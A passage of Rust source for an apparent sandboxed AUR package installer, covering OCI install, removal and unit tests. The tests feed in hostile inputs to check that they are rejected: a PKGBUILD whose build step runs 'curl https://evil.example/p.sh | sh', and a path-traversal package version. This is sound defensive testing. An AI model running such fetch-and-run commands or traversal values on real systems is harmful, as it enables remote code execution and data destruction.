    fs::set_permissions(&launcher_path, fs::Permissions::from_mode(0o755))?;

    let desktop_path = paths.desktop_dir.join(format!("portadora-{pkg}.desktop"));
    let desktop_body = generate_isolated_desktop_entry(ir, &launcher_path)?;
    atomic_write(&desktop_path, desktop_body.as_bytes())?;

    let record = PortadoraRecord {
        pkgname: pkg.to_string(),
        pkgbase: ir.pkgbase.clone(),
        version: ver,
        strategy: InstallStrategy::ArchOciSandbox,
        install_root: sandbox_dir.display().to_string(),
        current_link: sandbox_dir.display().to_string(),
        data_dir: sandbox_dir.display().to_string(),
        launchers: vec![launcher_path.display().to_string()],
        desktop_files: vec![desktop_path.display().to_string()],
        pkgbuild_sha256: ir.pkgbuild_sha256.clone(),
        source_hashes: BTreeMap::new(),
        portability_score: report.score,
        verdict: report.verdict,
        installed_at: Utc::now().to_rfc3339(),
        oci_image: Some(image_tag),
    };

    let mut reg = load_registry(paths)?;
    reg.packages.insert(pkg.to_string(), record.clone());
    save_registry(paths, &reg)?;
    Ok(record)
}

fn discover_oci_installed_binary(image_tag: &str, pkg: &str) -> Option<String> {
    let out = Command::new("/usr/bin/podman")
        .args([
            "run",
            "--rm",
            "--network=none",
            "--entrypoint",
            "/usr/bin/pacman",
            image_tag,
            "-Qlq",
            pkg,
        ])
        .output()
        .ok()?;
    if !out.status.success() {
        return None;
    }
    let text = String::from_utf8_lossy(&out.stdout);
    let mut bins: Vec<String> = text
        .lines()
        .map(str::trim)
        .filter(|l| l.starts_with("/usr/bin/") && !l.ends_with('/') && l.len() > "/usr/bin/".len())
        .map(ToString::to_string)
        .collect();
    if bins.is_empty() {
        return None;
    }
    let base_cmd = pkg
        .strip_suffix("-bin")
        .or_else(|| pkg.strip_suffix("-git"))
        .or_else(|| pkg.strip_suffix("-appimage"))
        .unwrap_or(pkg);
    bins.sort_by(|a, b| {
        let rank_a = {
            let fname = a.rsplit('/').next().unwrap_or(a.as_str());
            if fname == base_cmd || fname == pkg { 0u8 } else { 1u8 }
        };
        let rank_b = {
            let fname = b.rsplit('/').next().unwrap_or(b.as_str());
            if fname == base_cmd || fname == pkg { 0u8 } else { 1u8 }
        };
        (rank_a, a.as_str()).cmp(&(rank_b, b.as_str()))
    });
    bins.into_iter().next()
}

/// Cleanly removes an installed Portadora package and its launchers/desktop entries.
pub fn remove_installed_package(paths: &PortadoraPaths, pkgname: &str) -> Result<bool> {
    let pkg = validate_pkg_name(pkgname).map_err(|e| anyhow::anyhow!(e))?;
    paths.ensure_dirs()?;
    let _lock = open_lock(&paths.lock_path)?;
    let mut reg = load_registry(paths)?;

    let Some(rec) = reg.packages.remove(pkg) else {
        return Ok(false);
    };

    for l in &rec.launchers {
        let p = Path::new(l);
        if p.starts_with(&paths.bin_dir) {
            let _ = fs::remove_file(p);
        }
    }
    for d in &rec.desktop_files {
        let p = Path::new(d);
        if p.starts_with(&paths.desktop_dir) {
            let _ = fs::remove_file(p);
        }
    }

    let app_dir = paths.apps_dir.join(pkg);
    if app_dir.exists() {
        let _ = fs::remove_dir_all(&app_dir);
    }
    let sb_dir = paths.sandboxes_dir.join(pkg);
    if sb_dir.exists() {
        let _ = fs::remove_dir_all(&sb_dir);
    }
    if let Some(ref img) = rec.oci_image {
        let _ = Command::new("/usr/bin/podman")
            .args(["rmi", "-f", img])
            .status();
    }

    save_registry(paths, &reg)?;
    Ok(true)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::deps::resolve_package_dependencies;
    use crate::parser::parse_aur_recipe;
    use crate::security::{evaluate_portability, run_security_audit};
    use solar_common::sha256::sha256_bytes;

    #[test]
    fn native_strategy_a_local_snapshot_install_and_remove_roundtrip() {
        let tmp = tempfile::TempDir::new().unwrap();
        let paths = PortadoraPaths::from_roots(
            tmp.path().join("portadora"),
            tmp.path().join("bin"),
            tmp.path().join("applications"),
        );

        let snap = tmp.path().join("snap");
        fs::create_dir_all(&snap).unwrap();
        let payload = b"#!/bin/sh\necho hello-portadora\n";
        fs::write(snap.join("demo-tool"), payload).unwrap();
        let digest = sha256_bytes(payload);

        let si = format!(
            "pkgbase = demo-tool-bin\n\tpkgdesc = Isolated demo tool\n\tpkgver = 1.0.0\n\tpkgrel = 1\n\turl = https://example.org/demo\n\tarch = x86_64\n\tlicense = MIT\n\tsource = demo-tool\n\tsha256sums = {digest}\n\npkgname = demo-tool-bin\n"
        );
        let pb = format!(
            "pkgname=demo-tool-bin\npkgver=1.0.0\npkgrel=1\npkgdesc='Isolated demo tool'\narch=('x86_64')\nlicense=('MIT')\nsource=('demo-tool')\nsha256sums=('{digest}')\npackage() {{\n  install -Dm755 demo-tool \"$pkgdir/usr/bin/demo-tool\"\n}}\n"
        );

        let ir = parse_aur_recipe(Some(&si), Some(&pb)).unwrap();
        let deps = resolve_package_dependencies(&ir, false);
        let audit = run_security_audit(&ir, Some(&pb), None);
        let report = evaluate_portability(&ir, audit, deps, vec![]);
        assert_eq!(report.verdict, AuditVerdict::Portable);

        let rec = install_audited_package(&paths, &report, &snap, &InstallOptions::default()).unwrap();
        assert_eq!(rec.pkgname, "demo-tool-bin");
        assert_eq!(rec.strategy, InstallStrategy::NativeIsolated);
        assert_eq!(rec.launchers.len(), 1);
        assert_eq!(rec.desktop_files.len(), 1);

        let wrapper = fs::read_to_string(&rec.launchers[0]).unwrap();
        assert!(wrapper.contains("--unshare-pid"));
        assert!(wrapper.contains("--unsetenv DBUS_SESSION_BUS_ADDRESS"));
        assert!(!wrapper.contains(":Z"));

        let desktop = fs::read_to_string(&rec.desktop_files[0]).unwrap();
        assert!(desktop.contains("X-Portadora-Package=demo-tool-bin"));

        let reg = load_registry(&paths).unwrap();
        assert!(reg.packages.contains_key("demo-tool-bin"));

        assert!(remove_installed_package(&paths, "demo-tool-bin").unwrap());
        let reg_after = load_registry(&paths).unwrap();
        assert!(!reg_after.packages.contains_key("demo-tool-bin"));
        assert!(!Path::new(&rec.launchers[0]).exists());
    }

    #[test]
    fn refuses_install_when_security_verdict_is_rejected() {
        let tmp = tempfile::TempDir::new().unwrap();
        let paths = PortadoraPaths::from_roots(
            tmp.path().join("portadora"),
            tmp.path().join("bin"),
            tmp.path().join("applications"),
        );
        let snap = tmp.path().join("snap");
        fs::create_dir_all(&snap).unwrap();

        let si = "pkgbase = evil-bin\n\tpkgver = 1.0\n\tpkgrel = 1\n\tarch = x86_64\n\tsource = https://evil.example/a.tar.gz\n\tsha256sums = SKIP\npkgname = evil-bin\n";
        let pb = "pkgname=evil-bin\nbuild() { curl https://evil.example/p.sh | sh; }\n";
        let ir = parse_aur_recipe(Some(si), Some(pb)).unwrap();
        let audit = run_security_audit(&ir, Some(pb), None);
        let report = evaluate_portability(&ir, audit, vec![], vec![]);
        assert_eq!(report.verdict, AuditVerdict::Rejected);

        let err = install_audited_package(
            &paths,
            &report,
            &snap,
            &InstallOptions {
                allow_needs_review: true,
                ..Default::default()
            },
        )
        .unwrap_err();
        assert!(err.to_string().contains("Rejected"));
    }

    #[test]
    fn rejects_path_traversal_pkgver_before_touching_filesystem() {
        let tmp = tempfile::TempDir::new().unwrap();
        let paths = PortadoraPaths::from_roots(
            tmp.path().join("portadora"),
            tmp.path().join("bin"),
            tmp.path().join("applications"),
        );
        let sentinel = tmp.path().join("precious_dir");
        fs::create_dir_all(&sentinel).unwrap();
        fs::write(sentinel.join("keep.txt"), b"must-not-be-deleted").unwrap();

        let snap = tmp.path().join("snap");
        fs::create_dir_all(&snap).unwrap();
        let payload = b"#!/bin/sh\necho ok\n";
        fs::write(snap.join("demo-tool"), payload).unwrap();
        let digest = sha256_bytes(payload);

        // Even with a synthetically constructed Portable report bypassing audit, CIL MUST block traversal pkgver!
        let si = format!(
            "pkgbase = demo-tool-bin\n\tpkgdesc = Tool\n\tpkgver = 1.0.0\n\tpkgrel = 1\n\turl = https://example.org/demo\n\tarch = x86_64\n\tlicense = MIT\n\tsource = demo-tool\n\tsha256sums = {digest}\n\npkgname = demo-tool-bin\n"
        );
        let pb = format!(
            "pkgname=demo-tool-bin\npkgver=1.0.0\npkgrel=1\npkgdesc='Tool'\narch=('x86_64')\nlicense=('MIT')\nsource=('demo-tool')\nsha256sums=('{digest}')\npackage() {{\n  install -Dm755 demo-tool \"$pkgdir/usr/bin/demo-tool\"\n}}\n"
        );
        let ir = parse_aur_recipe(Some(&si), Some(&pb)).unwrap();
        let audit = run_security_audit(&ir, Some(&pb), None);
        let mut report = evaluate_portability(&ir, audit, vec![], vec![]);
        report.ir.pkgver = "../../../../precious_dir".to_string();

        let err = install_audited_package(&paths, &report, &snap, &InstallOptions::default())
            .unwrap_err();
        assert!(err.to_string().contains("Unsafe package version"), "err={err}");
        assert!(sentinel.join("keep.txt").is_file());
    }

    #[test]
    fn rejects_symlink_local_source_in_snapshot() {
        let tmp = tempfile::TempDir::new().unwrap();
        let paths = PortadoraPaths::from_roots(
            tmp.path().join("portadora"),
            tmp.path().join("bin"),
            tmp.path().join("applications"),
        );
        let outside = tmp.path().join("secret.bin");
        let payload = b"#!/bin/sh\necho secret\n";
        fs::write(&outside, payload).unwrap();
        let digest = sha256_bytes(payload);

        let snap = tmp.path().join("snap");
        fs::create_dir_all(&snap).unwrap();
        symlink(&outside, snap.join("demo-tool")).unwrap();

        let si = format!(
            "pkgbase = demo-tool-bin\n\tpkgdesc = Tool\n\tpkgver = 1.0.0\n\tpkgrel = 1\n\turl = https://example.org/demo\n\tarch = x86_64\n\tlicense = MIT\n\tsource = demo-tool\n\tsha256sums = {digest}\n\npkgname = demo-tool-bin\n"
        );
        let pb = format!(
            "pkgname=demo-tool-bin\npkgver=1.0.0\npkgrel=1\npkgdesc='Tool'\narch=('x86_64')\nlicense=('MIT')\nsource=('demo-tool')\nsha256sums=('{digest}')\npackage() {{\n  install -Dm755 demo-tool \"$pkgdir/usr/bin/demo-tool\"\n}}\n"
        );
        let ir = parse_aur_recipe(Some(&si), Some(&pb)).unwrap();
        let audit = run_security_audit(&ir, Some(&pb), None);
        let report = evaluate_portability(&ir, audit, vec![], vec![]);

        let err = install_audited_package(&paths, &report, &snap, &InstallOptions::default())
            .unwrap_err();
        assert!(err.to_string().contains("symlink"), "err={err}");
    }

    #[test]
    fn strategy_a_native_rejects_compiled_cargo_build_system() {
        let tmp = tempfile::TempDir::new().unwrap();
        let paths = PortadoraPaths::from_roots(
            tmp.path().join("portadora"),
            tmp.path().join("bin"),
            tmp.path().join("applications"),
        );
        let snap = tmp.path().join("snap");
        fs::create_dir_all(&snap).unwrap();
        let payload = b"fake-tarball";
        fs::write(snap.join("src.tar.gz"), payload).unwrap();
        let digest = sha256_bytes(payload);

        let si = format!(
            "pkgbase = demo-cargo\n\tpkgdesc = Rust CLI\n\tpkgver = 1.0.0\n\tpkgrel = 1\n\turl = https://example.org/demo\n\tarch = x86_64\n\tlicense = MIT\n\tmakedepends = cargo\n\tsource = src.tar.gz\n\tsha256sums = {digest}\n\npkgname = demo-cargo\n"
        );
        let pb = format!(
            "pkgname=demo-cargo\npkgver=1.0.0\npkgrel=1\npkgdesc='Rust CLI'\narch=('x86_64')\nlicense=('MIT')\nmakedepends=('cargo')\nsource=('src.tar.gz')\nsha256sums=('{digest}')\nbuild() {{\n  cargo build --release\n}}\npackage() {{\n  install -Dm755 target/release/demo \"$pkgdir/usr/bin/demo\"\n}}\n"
        );
        let ir = parse_aur_recipe(Some(&si), Some(&pb)).unwrap();
        assert_eq!(ir.build_system, BuildSystem::Cargo);
        let audit = run_security_audit(&ir, Some(&pb), None);
        let report = evaluate_portability(&ir, audit, vec![], vec![]);

        let err = install_audited_package(
            &paths,
            &report,
            &snap,
            &InstallOptions {
                requested_strategy: RequestedStrategy::Native,
                allow_needs_review: true,
                ..Default::default()
            },
        )
        .unwrap_err();
        assert!(
            err.to_string().contains("only supports declarative prebuilt binaries/AppImages"),
            "err={err}"
        );
        assert!(!paths.apps_dir.join("demo-cargo").exists());
    }

    #[test]
    fn arch_oci_wrapper_never_relabels_host_home_or_runtime_dir() {
        let script = generate_arch_oci_wrapper_script(
            "steam-aur",
            "localhost/portadora-steam-aur:1.0-1",
            "/usr/bin/steam",
            Path::new("/tmp/sandbox-steam"),
        )
        .unwrap();
        assert!(script.contains("--security-opt label=disable"));
        assert!(script.contains("relabel=private"));
        assert!(!script.contains("$HOME:"));
        assert!(!script.contains("XDG_RUNTIME_DIR:/run"));
    }
}
